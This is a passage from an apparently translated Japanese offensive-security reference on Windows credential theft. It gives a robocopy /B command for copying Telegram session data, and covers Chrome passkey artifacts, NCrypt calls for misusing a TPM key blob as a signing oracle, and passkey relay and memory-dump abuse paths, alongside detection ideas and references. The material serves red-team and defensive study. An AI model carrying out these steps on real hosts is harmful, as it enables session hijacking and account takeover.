通常の読み取りに失敗し、プロセスのトークンに`SeBackupPrivilege`が**すでに含まれ、有効になっている**場合は、バックアップ対応アクセスが代替手段になります。ただし、この方法で特権を取得したり、プロセスを昇格させたりすることはありません。必要なトークン特権が存在する場合、`CreateFileW`に`FILE_FLAG_BACKUP_SEMANTICS`を指定すると、バックアップ／復元セマンティクスを要求し、ファイルのセキュリティチェックを回避できます。ただし、このフラグだけでは、互換性のない共有ロックを回避できません。<sup>[[10]](#references)[[11]](#references)</sup>

使用中でロックされたファイルには**ボリュームシャドウコピー**を作成して読み取ります。ACLによってアクセスを拒否されたファイルには、`robocopy /B`を使うと、バックアップモードでファイルとディレクトリのACLを回避できます。<sup>[[10]](#references)[[12]](#references)</sup>

```cmd
whoami /priv
robocopy "%APPDATA%\Telegram Desktop\tdata" "C:\Temp\tdata" /E /B
```

帯域幅を節約したいインプラントは、まずファイルパスの一覧だけを送信し、スナップショット識別子と、C2側ですでに保存されているパスを受け取ってから、不足しているファイルだけをアップロードする場合があります。したがって、`tdata`を再帰的に列挙した後の小規模な差分転送であっても、セッション窃取が成功している可能性があります。<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-containment"></span>検知と封じ込め

Telegram以外のプロセスによる`tdata`への再帰的なアクセスと、`SeBackupPrivilege`の有効化、バックアップセマンティクスを指定したファイルオープン、VSSの動作、または`/B`を使用する子プロセス`robocopy.exe`を関連付けて調査します。また、`%APPDATA%`と`%LOCALAPPDATA%\Packages`の両方が短時間に列挙された後、同じプロセスから外部接続が行われていないかも調査します。侵害後は、**設定 → デバイス**（または**プライバシーとセキュリティ → アクティブなセッション**）で、見覚えのないセッションを終了させます。2段階認証を有効にするだけでは、すでに窃取された認証を無効化できません。<sup>[[10]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="passkeys--webauthn-credential-theft-from-chrome-on-windows"></span>Windows版Chromeからのパスキー／WebAuthn認証情報の窃取

**Chromeと同期済みのGoogleパスワードマネージャーのパスキー**を使用しているWindowsホストで、**被害ユーザー**としてコード実行を獲得できれば、パスキーは**管理者権限やSYSTEM権限がなくても**、侵害後の標的として注目に値します。<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="interesting-local-artifacts"></span>注目すべきローカルの痕跡

```text
%LocalAppData%\Google\Chrome\User Data\<Profile>\Sync Data\LevelDB
%LocalAppData%\Google\Chrome\User Data\<Profile>\passkey_enclave_state
```

- **`Sync Data\LevelDB`** には、protobuf形式でエンコードされた **`WebauthnCredentialSpecifics`** レコードが保存されています。同一ユーザーのプロセスは、同期されたパスキーの**RP ID**、**ユーザー名**、**認証情報ID**、および暗号化された秘密鍵の情報を列挙できます。<sup>[[5]](#references)</sup>
- **`passkey_enclave_state`** には、**`wrapped_identity_private_key`** や、同期された認証情報の復元に使うラップ済みシークレットなど、ローカルデバイスの登録状態が保存されています。<sup>[[4]](#references)</sup>

迅速なトリアージ：

```powershell
Get-ChildItem "$env:LOCALAPPDATA\Google\Chrome\User Data" -Recurse -Force |
  Where-Object { $_.FullName -match 'passkey_enclave_state|Sync Data\\LevelDB' } |
  Select-Object FullName, Length, LastWriteTime
```

### <span class="translation-source-anchor" id="tpm-bound-key-blobs-can-still-be-abused-as-a-local-signing-oracle"></span>TPMに紐付いた鍵のブロブも、ローカル署名オラクルとして悪用される可能性がある

ブラウザーがTPMで保護されたID鍵を **`NCRYPT_OPAQUE_KEY_BLOB`** としてエクスポートし、そのブロブをユーザーがアクセスできる状態に保存する場合、マルウェアは生の秘密鍵を**抽出する必要はありません**。**同じマシン**上でブロブを再インポートし、ローカル TPM に攻撃者が制御するデータへの署名を要求するだけです:<sup>[[4]](#references)[[6]](#references)</sup>

```c
NCryptOpenStorageProvider(...)
NCryptImportKey(..., NCRYPT_OPAQUE_KEY_BLOB, ...)
NCryptSignHash(...)
```

つまり、**ハードウェアへの紐付けによってデバイス外へのエクスポートは防げても、侵害されたエンドポイントで同一ユーザーが使用することは防げません**。

### <span class="translation-source-anchor" id="practical-abuse-paths"></span>実際に想定される悪用経路

1. **パスキー／デバイスIDの中継**<sup>[[4]](#references)</sup>
   - ChromeのLevelDBから`WebauthnCredentialSpecifics`を列挙する。
   - パスキーでのログインを開始し、新しいWebAuthnチャレンジを取得する。
   - 盗んだ`wrapped_identity_private_key`のblobを被害者のTPMで使用し、クラウド認証器のリクエストバインディングに署名する。
   - 返されたアサーションをリライングパーティに中継する。
   - RPが`userVerification=preferred`を受け入れる場合や、**`UV=0`** のアサーションを拒否しない場合は、特に有効である。
2. **保留中のUVキー乗っ取り**<sup>[[4]](#references)</sup>
   - `passkey_enclave_state`を削除するか、有効な署名付き`device/forget`操作を送信して、再登録を強制する。
   - 登録後もデバイスが **`uv_key_pending`** の状態であれば、攻撃者が制御するUV公開鍵を登録する。
   - プロバイダーが新しいUVキーのアテステーション／セキュアハードウェア由来を検証しない場合、以降の攻撃者キーによる署名は **`UV=1`** として扱われる。
3. **マスターシークレット／SDSの復旧時窃取**<sup>[[4]](#references)</sup>
   - 復旧または再参加を強制し、Chromeに同期パスキーのマスターシークレットを取得させる。
   - `passkey_enclave_state`の再作成／変更を監視し、平文の**セキュリティドメインシークレット（SDS）** がメモリ上に存在する間にChromeのメモリをダンプする。
   - 復元したSDSを使って、すべての`WebauthnCredentialSpecifics`レコード内の暗号化フィールドを復号し、持ち運び可能なWebAuthn秘密鍵を復元する。

### <span class="translation-source-anchor" id="dfir--detection-ideas"></span>DFIR／検知のアイデア

- `passkey_enclave_state`の**削除／再作成**を監視する。<sup>[[4]](#references)</sup>
- ブラウザー以外のプロセスによるChromeの **`Sync Data\LevelDB`** への異常なアクセスを検知する。
- **Chromeのメモリダンプ**や、疑わしいプロセス間メモリアクセスを検知する。
- **Google パスワード マネージャーの復旧PIN**のプロンプトが繰り返し表示されたり、予期しない再登録が発生したりしていないか調査する。
- 同期パスキーではWebAuthnの **`signCount`** が一定のままの場合が多く、役に立たないことがあるため、従来型のクローン検出は効果が薄い点に留意する。
## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Unit 42 – 高価値セクターを標的とした、長年にわたり検知されなかった作戦の調査](https://unit42.paloaltonetworks.com/cl-unk-1068-targets-critical-sectors/)
- [2] [0xdf – HTB/VulnLab JobTwo：SMTP経由のWord VBAマクロフィッシング → hMailServerの認証情報復号 → Veeam CVE-2023-27532によるSYSTEM権限取得](https://0xdf.gitlab.io/2026/01/27/htb-jobtwo.html)
- [3] [チェック・ポイント・リサーチ – Ink Dragonの内部：ステルス性の高い攻撃作戦のリレーネットワークと内部構造を解明](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [4] [Unit 42 – パスキーを突破せよ：パスワードレス認証における新たな攻撃対象領域](https://unit42.paloaltonetworks.com/passwordless-authentication-security-risks/)
- [5] [Chromium – `webauthn_credential_specifics.proto`](https://chromium.googlesource.com/chromium/src/+/main/components/sync/protocol/webauthn_credential_specifics.proto)
- [6] [Microsoft – `NCryptCreatePersistedKey` / CNGキー ストレージ](https://learn.microsoft.com/en-us/windows/win32/api/ncrypt/nf-ncrypt-ncryptcreatepersistedkey)
- [7] [0xWord – Windowsのハッキング：Microsoftのシステムとネットワークへの攻撃](https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html)
- [8] [Active Directoryデータストアの実際の仕組み：NTDS.ditの内部（第1部）](https://blog.chrisse.se/?p=762)
- [9] [en.hackndo.com - リモートでのLSASSダンプによるパスワード取得](https://en.hackndo.com/remote-lsass-dump-passwords)
- [10] [Kaspersky Securelist – Armored Likho、Stillツールキットでサイバースパイ活動の武器を拡充](https://securelist.com/armored-likho-still-toolkit/121033)
- [11] [Microsoft Learn – CreateFileW関数と`FILE_FLAG_BACKUP_SEMANTICS`](https://learn.microsoft.com/en-us/windows/win32/api/fileapi/nf-fileapi-createfilew)
- [12] [Microsoft Learn – Robocopyの`/B`バックアップモード](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/robocopy)
- [13] [Telegram FAQ – アクティブなセッションの終了](https://telegram.org/faq)
- [14] [Microsoft Learn：リモート資格情報ガードと制限付き管理者](https://learn.microsoft.com/en-us/windows/security/identity-protection/remote-credential-guard)
- [15] [Microsoft Learn：資格情報の保護と管理](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/credentials-protection-and-management)
- [16] [S12 DumpNTDS.cpp](https://github.com/S12cybersecurity/HandleRedirect/blob/main/DumpNTDS/DumpNTDS/DumpNTDS.cpp)
- [17] [VMkatz - 対応する入力形式とクイックスタート](https://github.com/nikaiw/VMkatz)
- [18] [0xdf - HTB: チェックポイント](https://0xdf.gitlab.io/2026/10/24/htb-checkpoint.html)
- [19] [Unit 42 – QUICとCovert：HTTP/3を活用する新種のRATが東南アジアの政府機関を標的に](https://unit42.paloaltonetworks.com/custom-rats-target-southeast-asia-governments)
